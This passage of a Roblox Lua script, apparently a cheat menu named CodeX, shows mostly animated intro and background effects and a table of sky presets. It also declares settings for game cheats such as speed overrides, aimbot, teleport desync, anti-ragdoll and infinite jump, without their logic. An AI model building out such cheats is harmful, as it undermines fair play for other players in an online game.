    TweenService:Create(bg,TweenInfo.new(.5,Enum.EasingStyle.Quad),{BackgroundTransparency=.08}):Play()
    TweenService:Create(wipeTop,TweenInfo.new(.7,Enum.EasingStyle.Quint,Enum.EasingDirection.InOut),{Position=UDim2.new(0,0,-.5,0)}):Play()
    TweenService:Create(wipeBottom,TweenInfo.new(.7,Enum.EasingStyle.Quint,Enum.EasingDirection.InOut),{Position=UDim2.new(0,0,1,0)}):Play()
    task.delay(.18,function()
        if not titleHolder.Parent then return end
        TweenService:Create(titleHolder,TweenInfo.new(.72,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{
            Position=UDim2.fromScale(.5,.43),Rotation=0
        }):Play()
        TweenService:Create(holderScale,TweenInfo.new(.72,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=1}):Play()
        TweenService:Create(glow,TweenInfo.new(.46,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{TextTransparency=.72}):Play()
        TweenService:Create(logo,TweenInfo.new(.46,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{TextTransparency=0}):Play()
    end)

    for _,letter in ipairs(letters) do
        task.spawn(function()
            letter.cell.Position=UDim2.new(0,0,-.6,0);letter.cell.Rotation=math.random(-25,25);letter.scale.Scale=.3
            task.wait((letter.index-1)*.055)
            if not letter.label.Parent then return end
            letter.label.TextTransparency=0
            TweenService:Create(letter.cell,TweenInfo.new(.45,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{
                Position=UDim2.new(0,0,0,0),Rotation=0
            }):Play()
            TweenService:Create(letter.scale,TweenInfo.new(.45,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=1}):Play()
        end)
    end
    TweenService:Create(loadingText,TweenInfo.new(.6),{TextTransparency=0}):Play()
    TweenService:Create(barBack,TweenInfo.new(.4),{BackgroundTransparency=.25}):Play()
    TweenService:Create(discord,TweenInfo.new(.6),{TextTransparency=0}):Play()

    local finishLead=.55
    TweenService:Create(barFill,TweenInfo.new(math.max(.1,introDuration-finishLead),Enum.EasingStyle.Linear),{
        Size=UDim2.new(1,0,1,0)
    }):Play()
    task.spawn(function()
        while bg.Parent do
            bgGradient.Rotation=(bgGradient.Rotation+1)%360
            task.wait(.03)
        end
    end)
    task.spawn(function()
        while glow.Parent do
            glowShimmer.Offset=Vector2.new(-1,0);logoShimmer.Offset=Vector2.new(-1,0);discordShimmer.Offset=Vector2.new(-1,0)
            TweenService:Create(glowShimmer,TweenInfo.new(.32,Enum.EasingStyle.Linear),{Offset=Vector2.new(1,0)}):Play()
            TweenService:Create(logoShimmer,TweenInfo.new(.32,Enum.EasingStyle.Linear),{Offset=Vector2.new(1,0)}):Play()
            TweenService:Create(discordShimmer,TweenInfo.new(.32,Enum.EasingStyle.Linear),{Offset=Vector2.new(1,0)}):Play()
            task.wait(.52)
        end
    end)
    for _,letter in ipairs(letters) do
        task.spawn(function()
            task.wait(math.random(1,100)/100)
            while letter.cell.Parent do
                TweenService:Create(letter.cell,TweenInfo.new(1.1,Enum.EasingStyle.Sine,Enum.EasingDirection.InOut),{
                    Position=UDim2.new(0,0,-.06,0),Rotation=math.random(-3,3)
                }):Play()
                task.wait(1.1)
                if not letter.cell.Parent then break end
                TweenService:Create(letter.cell,TweenInfo.new(1.1,Enum.EasingStyle.Sine,Enum.EasingDirection.InOut),{
                    Position=UDim2.new(0,0,0,0),Rotation=math.random(-3,3)
                }):Play()
                task.wait(1.1)
            end
        end)
    end

    while introGui.Parent and not introFinished and tick()-started<introDuration-finishLead do task.wait(.03) end
    if introFinished then return end
    TweenService:Create(holderScale,TweenInfo.new(.45,Enum.EasingStyle.Quad,Enum.EasingDirection.In),{Scale=1.25}):Play()
    for _,letter in ipairs(letters) do TweenService:Create(letter.label,TweenInfo.new(.4),{TextTransparency=1}):Play() end
    TweenService:Create(glow,TweenInfo.new(.4),{TextTransparency=1}):Play()
    TweenService:Create(logo,TweenInfo.new(.4),{TextTransparency=1}):Play()
    TweenService:Create(loadingText,TweenInfo.new(.4),{TextTransparency=1}):Play()
    TweenService:Create(barBack,TweenInfo.new(.4),{BackgroundTransparency=1}):Play()
    TweenService:Create(barFill,TweenInfo.new(.4),{BackgroundTransparency=1}):Play()
    TweenService:Create(discord,TweenInfo.new(.4),{TextTransparency=1}):Play()
    TweenService:Create(bg,TweenInfo.new(.5),{BackgroundTransparency=1}):Play()
    while not introFinished and tick()-started<introDuration do task.wait(.02) end
    finishIntro()
end)

repeat task.wait() until game:IsLoaded()


local CANDY_SKY_TAG = "MoveeSkyTheme"
local currentSkyTheme = "Night"
local CANDY_SKY_PRESETS = {
    ["Off"]={kind="off"},
    ["Night"]={clock=0,brightness=2,ambient={20,20,40},outAmb={20,20,40},skybox={Bk="rbxassetid://12064107",Dn="rbxassetid://12064152",Ft="rbxassetid://12064121",Lf="rbxassetid://12064115",Rt="rbxassetid://12064124",Up="rbxassetid://12064131",stars=5000},atm={dens=0.45,color={120,60,180},decay={60,20,100},glare=0.5,haze=1.2}},
    ["Aurora"]={clock=14,brightness=3,ambient={150,120,150},outAmb={160,130,150},atm={dens=0.55,color={255,80,200},decay={255,20,150},glare=2.5,haze=3},clouds={cover=0.7,dens=0.7,color={255,240,250}}},
    ["Sunset"]={clock=17.5,brightness=2.5,ambient={255,140,80},outAmb={255,140,80},skybox={Bk="rbxassetid://600830446",Dn="rbxassetid://600831635",Ft="rbxassetid://600832720",Lf="rbxassetid://600833862",Rt="rbxassetid://600835177",Up="rbxassetid://600837955",stars=800},atm={dens=0.5,color={255,130,60},decay={255,80,30},glare=2,haze=2.5},clouds={cover=0.55,dens=0.55,color={255,200,140}}},
    ["Cyber"]={clock=21,brightness=2.2,ambient={90,130,170},outAmb={100,140,180},sky={stars=2000,moon=12},atm={dens=0.4,color={0,200,255},decay={150,0,255},glare=2,haze=2},clouds={cover=0.4,dens=0.6,color={100,200,255}}},
    ["Sakura"]={clock=11,brightness=3.5,ambient={170,150,160},outAmb={180,160,170},sky={sun=8},atm={dens=0.3,color={255,200,220},decay={255,170,200},glare=1,haze=1.5},clouds={cover=0.6,dens=0.4,color={255,250,252}}},
    ["Pink Night"]={clock=23,brightness=2.2,ambient={120,60,110},outAmb={140,70,120},sky={stars=5000,moon=22,sun=0,moonTex=true},atm={dens=0.5,color={255,80,180},decay={140,30,100},glare=0.7,haze=1.4},clouds={cover=0.3,dens=0.5,color={180,90,150}}},
    ["Blood Moon"]={clock=22.5,brightness=1.6,ambient={130,40,40},outAmb={150,50,50},sky={stars=1500,moon=28,sun=0,moonTex=true},atm={dens=0.6,color={220,30,30},decay={120,10,10},glare=1.4,haze=2},clouds={cover=0.5,dens=0.7,color={120,30,30}}},
    ["Emerald Dawn"]={clock=6.5,brightness=2.8,ambient={130,170,140},outAmb={140,180,150},sky={sun=18,moon=0,stars=0},atm={dens=0.4,color={80,200,140},decay={40,150,90},glare=1.8,haze=2.2},clouds={cover=0.5,dens=0.5,color={200,255,220}}},
    ["Volcanic"]={clock=19,brightness=2,ambient={180,80,40},outAmb={200,90,50},sky={stars=200,sun=12,moon=0},atm={dens=0.75,color={255,60,0},decay={180,20,0},glare=3,haze=3.5},clouds={cover=0.8,dens=0.9,color={120,40,20}}},
    ["Arctic"]={clock=9,brightness=3.2,ambient={200,220,235},outAmb={210,230,245},sky={sun=10,stars=0,moon=0},atm={dens=0.3,color={180,220,255},decay={140,200,240},glare=1.5,haze=1.8},clouds={cover=0.7,dens=0.6,color={250,253,255}}},
    ["Midnight Ocean"]={clock=1.5,brightness=1.7,ambient={60,90,130},outAmb={70,100,140},sky={stars=6000,moon=24,sun=0,moonTex=true},atm={dens=0.5,color={20,60,140},decay={10,30,90},glare=0.6,haze=1.5}},
    ["Vaporwave"]={clock=18,brightness=2.4,ambient={180,100,255},outAmb={180,100,255},skybox={Bk="rbxassetid://1417494030",Dn="rbxassetid://1417494146",Ft="rbxassetid://1417494253",Lf="rbxassetid://1417494402",Rt="rbxassetid://1417494499",Up="rbxassetid://1417494643",stars=3000},atm={dens=0.45,color={255,100,220},decay={120,60,255},glare=2.2,haze=2.4},clouds={cover=0.5,dens=0.55,color={200,150,255}}},
    ["Toxic"]={clock=13,brightness=2.5,ambient={140,180,80},outAmb={150,190,90},atm={dens=0.55,color={100,220,40},decay={60,150,20},glare=1.8,haze=2.6},clouds={cover=0.65,dens=0.7,color={180,255,120}}},
    ["Solar Eclipse"]={clock=12,brightness=0.9,ambient={50,40,60},outAmb={60,50,70},sky={stars=3500,sun=22,moon=0},atm={dens=0.5,color={255,140,40},decay={30,20,40},glare=2.8,haze=1.8}},
    ["Hellscape"]={clock=18,brightness=1.8,ambient={200,60,30},outAmb={220,70,40},sky={stars=100,sun=30,moon=0},atm={dens=0.85,color={255,30,0},decay={120,0,0},glare=3.5,haze=4},clouds={cover=0.95,dens=0.95,color={80,20,10}}},
    ["Heaven"]={clock=12,brightness=4,ambient={240,235,210},outAmb={250,245,220},sky={sun=16,moon=0,stars=0},atm={dens=0.25,color={255,250,220},decay={255,240,200},glare=3,haze=1.5},clouds={cover=0.85,dens=0.5,color={255,255,255}}},
    ["Storm"]={clock=15,brightness=1.4,ambient={90,90,110},outAmb={100,100,120},sky={stars=0,sun=6,moon=0},atm={dens=0.65,color={80,90,120},decay={40,50,80},glare=0.5,haze=3},clouds={cover=0.95,dens=0.95,color={60,65,80}}},
    ["Sunrise"]={clock=6.2,brightness=2.8,ambient={220,180,130},outAmb={230,190,140},sky={sun=22,stars=0,moon=0},atm={dens=0.45,color={255,180,100},decay={255,140,80},glare=2.4,haze=2.2},clouds={cover=0.4,dens=0.4,color={255,220,180}}},
    ["Deep Space"]={clock=0,brightness=1,ambient={30,25,50},outAmb={40,35,60},sky={stars=15000,moon=0,sun=0},atm={dens=0.08,color={15,5,40},decay={5,0,20},glare=0.2,haze=0.3}},
    ["Lavender Dream"]={clock=18.5,brightness=2.6,ambient={180,160,220},outAmb={190,170,230},sky={stars=800,moon=16,sun=0},atm={dens=0.4,color={200,160,255},decay={160,120,220},glare=1.4,haze=1.8},clouds={cover=0.55,dens=0.5,color={220,200,255}}},
    ["Inferno"]={clock=17.5,brightness=2.2,ambient={220,100,40},outAmb={235,110,50},sky={sun=26,moon=0,stars=0},atm={dens=0.6,color={255,90,20},decay={200,40,0},glare=3,haze=3.2},clouds={cover=0.7,dens=0.7,color={200,80,40}}},
    ["Mint Sky"]={clock=10,brightness=3.2,ambient={180,230,210},outAmb={190,240,220},sky={sun=10},atm={dens=0.32,color={150,255,210},decay={100,220,180},glare=1.6,haze=1.6},clouds={cover=0.55,dens=0.45,color={240,255,250}}},
    ["Pink"]={clock=14,brightness=2,ambient={255,180,220},outAmb={255,180,220},skybox={Bk="rbxassetid://271042516",Dn="rbxassetid://271077243",Ft="rbxassetid://271042556",Lf="rbxassetid://271042310",Rt="rbxassetid://271042467",Up="rbxassetid://271077733",stars=2000},atm={dens=0.4,color={255,180,220},decay={255,160,200},glare=1.2,haze=1.4}},
    ["Black Void"]={clock=0,brightness=2,ambient={0,0,0},outAmb={0,0,0},skybox={Bk="rbxassetid://0",Dn="rbxassetid://0",Ft="rbxassetid://0",Lf="rbxassetid://0",Rt="rbxassetid://0",Up="rbxassetid://0",stars=0}},
    ["Default Blue"]={clock=14,brightness=2,ambient={140,170,220},outAmb={140,170,220},skybox={Bk="rbxassetid://6444884337",Dn="rbxassetid://6444884785",Ft="rbxassetid://6444884337",Lf="rbxassetid://6444884337",Rt="rbxassetid://6444884337",Up="rbxassetid://6412503613",stars=3000}},
}
local SkyOrder={"Off","Night","Aurora","Sunset","Pink","Cyber","Sakura","Pink Night","Blood Moon","Emerald Dawn","Volcanic","Arctic","Midnight Ocean","Vaporwave","Toxic","Solar Eclipse","Hellscape","Heaven","Storm","Sunrise","Deep Space","Lavender Dream","Inferno","Mint Sky","Black Void","Default Blue"}
local function isAvailableSkyTheme(name)
    for _,option in ipairs(SkyOrder) do
        if option==name then return true end
    end
    return false
end
local function candyColor(rgb) return Color3.fromRGB(rgb[1],rgb[2],rgb[3]) end
local function CandyApplyCustomSky(mode)
    for _,child in ipairs(Lighting:GetChildren()) do if child:GetAttribute(CANDY_SKY_TAG) then pcall(function() child:Destroy() end) end end
    local terrain=workspace:FindFirstChildOfClass("Terrain")
    if terrain then for _,child in ipairs(terrain:GetChildren()) do if child:GetAttribute(CANDY_SKY_TAG) then pcall(function() child:Destroy() end) end end end
    local preset=CANDY_SKY_PRESETS[mode]
    if not preset or preset.kind=="off" then Lighting.ClockTime=14;Lighting.Brightness=2;Lighting.OutdoorAmbient=Color3.fromRGB(127,127,127);Lighting.Ambient=Color3.fromRGB(127,127,127);Lighting.FogEnd=100000;Lighting.GlobalShadows=true;return end
    Lighting.FogStart=0;Lighting.FogEnd=100000;Lighting.FogColor=Color3.fromRGB(200,200,200);Lighting.ColorShift_Top=Color3.fromRGB(0,0,0);Lighting.ColorShift_Bottom=Color3.fromRGB(0,0,0);Lighting.GlobalShadows=true
    Lighting.ClockTime=preset.clock or 14;Lighting.Brightness=preset.brightness or 2
    if preset.outAmb then Lighting.OutdoorAmbient=candyColor(preset.outAmb) end
    if preset.ambient then Lighting.Ambient=candyColor(preset.ambient) end
    if preset.skybox then
        local skyInst=Instance.new("Sky");skyInst:SetAttribute(CANDY_SKY_TAG,true)
        skyInst.SkyboxBk=preset.skybox.Bk;skyInst.SkyboxDn=preset.skybox.Dn
        skyInst.SkyboxFt=preset.skybox.Ft;skyInst.SkyboxLf=preset.skybox.Lf
        skyInst.SkyboxRt=preset.skybox.Rt;skyInst.SkyboxUp=preset.skybox.Up
        skyInst.StarCount=preset.skybox.stars or 3000
        skyInst.CelestialBodiesShown=true
        skyInst.Parent=Lighting
    elseif preset.sky then
        local skyInst=Instance.new("Sky");skyInst:SetAttribute(CANDY_SKY_TAG,true)
        if preset.sky.stars then skyInst.StarCount=preset.sky.stars end
        if preset.sky.moon then skyInst.MoonAngularSize=preset.sky.moon end
        if preset.sky.sun then skyInst.SunAngularSize=preset.sky.sun end
        if preset.sky.moonTex then skyInst.MoonTextureId="rbxasset://sky/moon.jpg" end
        skyInst.Parent=Lighting
    end
    if preset.atm then
        local atm=Instance.new("Atmosphere");atm:SetAttribute(CANDY_SKY_TAG,true)
        atm.Density=preset.atm.dens or 0.3;atm.Color=candyColor(preset.atm.color);atm.Decay=candyColor(preset.atm.decay);atm.Glare=preset.atm.glare or 1;atm.Haze=preset.atm.haze or 1;atm.Parent=Lighting
    end
    if preset.clouds and terrain then
        local clouds=Instance.new("Clouds");clouds:SetAttribute(CANDY_SKY_TAG,true)
        clouds.Cover=preset.clouds.cover or 0.5;clouds.Density=preset.clouds.dens or 0.5;clouds.Color=candyColor(preset.clouds.color);clouds.Parent=terrain
    end
end


TS=TweenService
LP=Players.LocalPlayer
NS,CS=60,30
local lastSpeedRoot=nil
local lastSpeedRootPosition=nil
local measuredCarrySpeed=0
local lastMeasuredCarryMode=false
local function carryDisplayValue()
    return tonumber(CS) or 30
end
local function carryInternalFromDisplay(value)
    return tonumber(value) or 30
end
local function formatCarryDisplay(value)
    local n=tonumber(value) or carryDisplayValue()
    local rounded=math.floor(n+0.5)
    if math.abs(n-rounded)<0.05 then return rounded end
    return tonumber(string.format("%.1f",n))
end
LAGGER_SPEED=30
LAGGER_CARRY_SPEED=15
carrySpeedActive = false
laggerModeEnabled = false
laggerCarryActive = false
speedMethod = "Velocity"
lastSpeedMethod = nil
hyperMult = 4
anchoredBySpeed=nil;bodyVel=nil;bodyPosition=nil;bodyForce=nil;bodyThrust=nil
linearVel=nil;vectorForce=nil;alignPos=nil;rocket=nil;rocketTarget=nil
attLinVel=nil;attVecForce=nil;attAlign=nil;speedTween=nil

antiRagdollEnabled,infJumpEnabled=false,false
antiRagdollMode="Splat"
ragdollMovementLockUntil=0
antiDieEnabled,antiFlingEnabled=false,false
galaxyEnabled=false
galaxyGravityPercent=70
antiE01Enabled=false
blueBallsAuraEnabled=false
blackBallsAuraEnabled=false
greenHornAuraEnabled=false
voidHornAuraEnabled=false
pinkHornAuraEnabled=false
infernoHornAuraEnabled=false
codexBatSkin="NONE"
local blueBallsOrbs={}
local blueBallsConnection=nil
local blueBallsDeathConnection=nil
local blackBallsOrbs={}
local blackBallsConnection=nil
local blackBallsDeathConnection=nil
minecraftTexturesEnabled=false
local minecraftRestores={}
local minecraftTextureConn=nil
startAntiE01,stopAntiE01=nil,nil
ANTI_FLING_THRESHOLD=80
GALAXY_DEFAULT_GRAVITY=196.2
GALAXY_HOP_POWER=35
GALAXY_HOP_COOLDOWN=.08
medusaCounterEnabled,batCounterEnabled,unwalkEnabled=false,false,false
medusaDebounce,medusaLastUsed,dropActive=false,0,false
autoLeftEnabled,autoRightEnabled=false,false
autoLeftSetVisual,autoRightSetVisual=nil,nil
speedLabel=nil
autoBatEnabled=false
autoBatSpeed=58
aimbotV2Enabled=false
aimbotV2Speed=58
aimbotV2Conn=nil
aimbotV2SetVisual=nil
batDesyncTpEnabled=false
batDesyncTpSetVisual=nil
mirrorTpDownEnabled=false
mirrorTpDownConn=nil
mirrorTpPreviousY={}
mirrorTpLastTeleport=0
mirrorTpDownSetVisual=nil
autoSwingEnabled=true
autoMoveSwingEnabled=false
autoMoveSwingInterval=0.3
_alSwingDebounce=false
_arSwingDebounce=false
autoBatSetVisual=nil
resetAutoBatMotion=nil
setBatCounterVisual=nil
startBatCounter,stopBatCounter=nil,nil
antiLagEnabled,removeAccessoriesEnabled,antiLagDescConn=false,false,nil
stretchRezEnabled,stretchRezConn,setStretchRezVisual=false,nil,nil
unwalkSavedAnimate,_anyKeyListening=nil,false
autoTPEnabled,autoTPHeight,autoTPConn,setAutoTPVisual=false,20,nil,nil
guiTransparencyEnabled,mobileButtonsEnabled,mobileButtonsLocked=false,true,true
mobileButtonsSize=64
circleButtonsEnabled=false
stealBarFrame=nil
ragdollStealTimeEnabled=false
ragdollStealPaused=false
mobBtnRefs={}
mobGuiRef=nil
fovValue=80
fovOptions={80,120,180}
fovIndex=1
laggerModePillRef=nil
carryModePillRef=nil
autoSwitchSpeedEnabled=false
mobBtnTransparencyEnabled=false
perButtonDragEnabled=false
-- Keep visibility keyed by the stable CodeX button IDs rather than by layout
-- order.  This makes saved choices survive additions and grouped reflows.
mobileButtonVisibility={reset=true,tpDown=true,drop=true,autoRight=true,autoLeft=true,desync=true,aimbot=true,lagger=true,laggerCarry=true,carry=true}
_GACC.mobileButtonPositions={}
_GACC.mobileGroupPosition={x=.86,y=.5}
_GACC.mobileButtonsGrouped=false
_GACC.pingDismissed=false
brainrotDetected=false
_GACC.safeModeEnabled=false
_GACC.safeModeActive=false
_GACC.autoCarrySpeedEnabled=false
_GACC.autoCarryEnemyBaseEnabled=false
_GACC.autoCarryEnemyBaseRange=35
_GACC.autoCarryEnemyBaseConn=nil
_GACC.autoCarryEnemyBaseVisual=nil
activeBatBillboard=nil
activeMedusaBillboard=nil
enemyAvatarsEnabled=false
enemyAvatarObjects={}
enemyAvatarConnections={}
local refreshEnemyAvatarColors=nil
ragdollGuiEnabled=true
persistentRagdollGui=nil
uiLocked=false
infJumpMode="manual"
holdInfJumpConn=nil
DROP_ASCEND_DURATION=0.2
DROP_ASCEND_SPEED=150
afterDropActionEnabled=false
afterDropActionMode="Off"
AFTER_DROP_ACTION_OPTIONS={"Off","Bat Aimbot","Bat TP"}
_GuiKeys = nil
pingNotification = nil
_perfFps,_perfPing=0,0


local bgImageRef = nil
local bgImageContainer = nil 
local bgImageCorner = nil
local _backgroundImageRefs = {}
local function applyBackgroundImage()
    local selected=backgroundEnabled and BACKGROUND_OPTIONS[backgroundIndex]
    local image=selected and selected.image or ""
    local tint=(selected and ADAPT_TINTED_BACKGROUNDS[backgroundIndex])
        and _GACC.accent or Color3.fromRGB(255,255,255)
    if bgImageRef then
        bgImageRef.Image=image
        bgImageRef.Visible=image~=""
        bgImageRef.ImageColor3=tint
        if image~="" then bgImageRef.ImageTransparency=0 end
    end
    for _,ref in ipairs(_backgroundImageRefs) do
        pcall(function()
            ref.Image=image
            ref.Visible=image~=""
            ref.ImageColor3=tint
            if image~="" then
                local configuredTransparency=ref:GetAttribute("CodeXBackgroundTransparency")
                if configuredTransparency~=nil then ref.ImageTransparency=configuredTransparency end
            end
        end)
    end
end

local fallingStarLayers={}
local backgroundStarsRevision=0
local function setFallingStarsEnabled(_on)
    fallingStarsEnabled=true
    backgroundStarsRevision=backgroundStarsRevision+1
    for _,layer in ipairs(fallingStarLayers) do
        if layer and layer.Parent then
            layer.Visible=fallingStarsEnabled
            if not fallingStarsEnabled then
                for _,child in ipairs(layer:GetChildren()) do child:Destroy() end
            end
        end
    end
end

local function setBackgroundStarsMode(_mode)
    backgroundStarsMode="Matrix"
    backgroundStarsRevision=backgroundStarsRevision+1
    for _,layer in ipairs(fallingStarLayers) do
        if layer and layer.Parent then
            for _,child in ipairs(layer:GetChildren()) do child:Destroy() end
        end
    end
end

local function addFallingStarfield(parent,name,zIndex)
    local layer=Instance.new("Frame")
    layer.Name=name or "CodeXFallingStars"
    layer.Size=UDim2.fromScale(1,1)
    layer.BackgroundTransparency=1
    layer.BorderSizePixel=0
    layer.ClipsDescendants=true
    layer.Active=false
    layer.ZIndex=zIndex or 1
    layer.Parent=parent
    layer.Visible=fallingStarsEnabled
    table.insert(fallingStarLayers,layer)

    local function spawnStar(initialY)
        if not layer or not layer.Parent then return end
        local size=math.random(2,6)
        local startX=math.random(20,980)/1000
        local startY=tonumber(initialY) or -.08
        local endX=math.clamp(startX+(math.random(-10,10)/100),-.05,1.05)
        local fullDuration=math.random(7,15)
        local duration=math.max(1.5,fullDuration*((1.08-startY)/1.16))
        local star=Instance.new("Frame")
        star.Name="CodeXFallingStar"
        star.AnchorPoint=Vector2.new(.5,.5)
        star.Size=UDim2.fromOffset(size,size)
        star.Position=UDim2.new(startX,0,startY,0)
        star.BackgroundColor3=Color3.fromRGB(255,255,255)
        star.BackgroundTransparency=math.random(0,25)/100
        star.BorderSizePixel=0
        star.Active=false
        star.ZIndex=layer.ZIndex+1
        star.Parent=layer
        local starCorner=Instance.new("UICorner")
        starCorner.CornerRadius=UDim.new(1,0)
        starCorner.Parent=star

        local glow=Instance.new("UIStroke")
        glow.Color=Color3.fromRGB(255,255,255)
        glow.Thickness=math.max(1,size/1.5)
        glow.Transparency=.65
        glow.Parent=star

        TweenService:Create(star,TweenInfo.new(duration,Enum.EasingStyle.Linear),{
            Position=UDim2.new(endX,0,1.08,0)
        }):Play()
        task.spawn(function()
            local elapsed=0
            while star and star.Parent and elapsed<duration do
                TweenService:Create(star,TweenInfo.new(.8,Enum.EasingStyle.Sine,Enum.EasingDirection.InOut),{BackgroundTransparency=.82}):Play()
                TweenService:Create(glow,TweenInfo.new(.8,Enum.EasingStyle.Sine,Enum.EasingDirection.InOut),{Transparency=1}):Play()
                task.wait(.8)
                if not star or not star.Parent then break end
                TweenService:Create(star,TweenInfo.new(.8,Enum.EasingStyle.Sine,Enum.EasingDirection.InOut),{BackgroundTransparency=.08}):Play()
                TweenService:Create(glow,TweenInfo.new(.8,Enum.EasingStyle.Sine,Enum.EasingDirection.InOut),{Transparency=.65}):Play()
                task.wait(.8)
                elapsed=elapsed+1.6
            end
        end)
        task.delay(duration,function()
            if star and star.Parent then star:Destroy() end
        end)
    end

    -- Seed the full panel immediately so the effect is visible from the first
    -- rendered frame instead of waiting for top-spawned stars to drift in.
    if fallingStarsEnabled then
        for _=1,24 do
            spawnStar(math.random(2,98)/100)
        end
    end

    task.spawn(function()
        while layer and layer.Parent do
            layer.Visible=fallingStarsEnabled
            if fallingStarsEnabled then
                spawnStar(-.08)
                if #layer:GetChildren()<12 then
                    for _=1,12-#layer:GetChildren() do spawnStar(math.random(2,98)/100) end
                end
            elseif #layer:GetChildren()>0 then
                for _,child in ipairs(layer:GetChildren()) do child:Destroy() end
            end
            task.wait(.22)
        end
    end)
    return layer
end

local function addBackgroundStarsLayer(parent,name,zIndex)
    local layer=Instance.new("Frame")
    layer.Name=name or "CodeXBackgroundStars"
    layer.Size=UDim2.fromScale(1,1)
    layer.BackgroundTransparency=1
    layer.BorderSizePixel=0
    layer.ClipsDescendants=true
    layer.Active=false
    layer.ZIndex=zIndex or 1
    layer.Visible=fallingStarsEnabled
    layer.Parent=parent
    table.insert(fallingStarLayers,layer)

    local function round(frame)
        local corner=Instance.new("UICorner")
        corner.CornerRadius=UDim.new(1,0)
        corner.Parent=frame
    end
    local function cleanLater(object,duration)
        task.delay(duration,function()
            if object and object.Parent then object:Destroy() end
        end)
    end
    local function spawnDot(startY,endY,fade,twinkle)
        local size=math.random(2,6)
        local startX=math.random(20,980)/1000
        local endX=math.clamp(startX+math.random(-12,12)/100,-.05,1.05)
        local duration=math.random(7,15)
        local dot=Instance.new("Frame")
        dot.Name="CodeXBackgroundParticle"
        dot.AnchorPoint=Vector2.new(.5,.5)
        dot.Size=UDim2.fromOffset(size,size)
        dot.Position=UDim2.new(startX,0,startY,0)
        dot.BackgroundColor3=Color3.fromRGB(255,255,255)
        dot.BackgroundTransparency=twinkle and math.random(0,25)/100 or .2
        dot.BorderSizePixel=0
        dot.Active=false
        dot.ZIndex=layer.ZIndex+1
        dot.Parent=layer
        round(dot)
        local glow=Instance.new("UIStroke",dot)
        glow.Color=Color3.fromRGB(255,255,255)
        glow.Thickness=math.max(1,size/1.5)
        glow.Transparency=.7
        local goal={Position=UDim2.new(endX,0,endY,0)}
        if fade then goal.BackgroundTransparency=1 end
        TweenService:Create(dot,TweenInfo.new(duration,Enum.EasingStyle.Linear),goal):Play()
        if twinkle then
            task.spawn(function()
                while dot and dot.Parent do
                    TweenService:Create(dot,TweenInfo.new(.8,Enum.EasingStyle.Sine,Enum.EasingDirection.InOut),{BackgroundTransparency=.82}):Play()
                    TweenService:Create(glow,TweenInfo.new(.8),{Transparency=1}):Play()
                    task.wait(.8)
                    if not dot or not dot.Parent then break end
                    TweenService:Create(dot,TweenInfo.new(.8,Enum.EasingStyle.Sine,Enum.EasingDirection.InOut),{BackgroundTransparency=.08}):Play()
                    TweenService:Create(glow,TweenInfo.new(.8),{Transparency=.7}):Play()
                    task.wait(.8)
                end
            end)
        end
        cleanLater(dot,duration)
    end
    local function spawnMatrix()
        local duration=math.random(3,7)
        local label=Instance.new("TextLabel")
        label.Name="CodeXMatrixCharacter"
        label.Size=UDim2.fromOffset(15,15)
        label.Position=UDim2.new(math.random(10,990)/1000,0,-.08,0)
        label.BackgroundTransparency=1
        label.Text=string.char(math.random(33,126))
        label.TextColor3=Color3.fromRGB(255,255,255)
        label.TextTransparency=.1
        label.Font=Enum.Font.Code
        label.TextSize=14
        label.ZIndex=layer.ZIndex+1
        label.Parent=layer
        TweenService:Create(label,TweenInfo.new(duration,Enum.EasingStyle.Linear),{
            Position=UDim2.new(label.Position.X.Scale,0,1.08,0),TextTransparency=1
        }):Play()
        cleanLater(label,duration)
    end
    local function spawnPulse()
        local pulse=Instance.new("Frame")
        pulse.Name="CodeXPulse"
        pulse.AnchorPoint=Vector2.new(.5,.5)
        pulse.Position=UDim2.fromScale(.5,.5)
        pulse.Size=UDim2.fromOffset(0,0)
        pulse.BackgroundTransparency=1
        pulse.ZIndex=layer.ZIndex+1
        pulse.Parent=layer
        round(pulse)
        local stroke=Instance.new("UIStroke",pulse)
        stroke.Color=Color3.fromRGB(255,255,255)
        stroke.Thickness=2
        TweenService:Create(pulse,TweenInfo.new(3,Enum.EasingStyle.Sine,Enum.EasingDirection.Out),{Size=UDim2.fromScale(1.5,1.5)}):Play()
        TweenService:Create(stroke,TweenInfo.new(3,Enum.EasingStyle.Sine,Enum.EasingDirection.Out),{Transparency=1}):Play()
        cleanLater(pulse,3)
    end
    local function spawnCircle()
        local duration=math.random(2,4)
        local circle=Instance.new("Frame")
        circle.Name="CodeXCircle"
        circle.AnchorPoint=Vector2.new(.5,.5)
        circle.Position=UDim2.fromScale(math.random(10,90)/100,math.random(10,90)/100)
        circle.Size=UDim2.fromOffset(0,0)
        circle.BackgroundTransparency=1
        circle.ZIndex=layer.ZIndex+1
        circle.Parent=layer
        round(circle)
        local stroke=Instance.new("UIStroke",circle)
        stroke.Color=Color3.fromRGB(255,255,255)
        stroke.Thickness=2
        TweenService:Create(circle,TweenInfo.new(duration,Enum.EasingStyle.Quad,Enum.EasingDirection.Out),{
            Size=UDim2.fromOffset(math.random(50,150),math.random(50,150))
        }):Play()
        TweenService:Create(stroke,TweenInfo.new(duration),{Transparency=1}):Play()
        cleanLater(circle,duration)
    end
    local function buildGrid()
        local grid=Instance.new("Frame")
        grid.Name="CodeXGrid"
        grid.Size=UDim2.fromScale(1,1)
        grid.BackgroundTransparency=1
        grid.ZIndex=layer.ZIndex+1
        grid.Parent=layer
        for i=1,10 do
            local h=Instance.new("Frame",grid)
            h.Name="H";h.Size=UDim2.new(1,0,0,1);h.Position=UDim2.fromScale(0,i/10)
            h.BackgroundColor3=Color3.fromRGB(255,255,255);h.BackgroundTransparency=.75;h.BorderSizePixel=0
            local v=Instance.new("Frame",grid)
            v.Name="V";v.Size=UDim2.new(0,1,1,0);v.Position=UDim2.fromScale(i/10,0)
            v.BackgroundColor3=Color3.fromRGB(255,255,255);v.BackgroundTransparency=.75;v.BorderSizePixel=0
        end
        return grid
    end

    task.spawn(function()
        local seenRevision=-1
        local grid=nil
        local gridOffset=0
        while layer and layer.Parent do
            layer.Visible=fallingStarsEnabled
            if seenRevision~=backgroundStarsRevision then
                seenRevision=backgroundStarsRevision
                for _,child in ipairs(layer:GetChildren()) do child:Destroy() end
                grid=nil
                if fallingStarsEnabled and backgroundStarsMode=="Default" then
                    for _=1,24 do spawnDot(math.random(2,98)/100,1.08,false,true) end
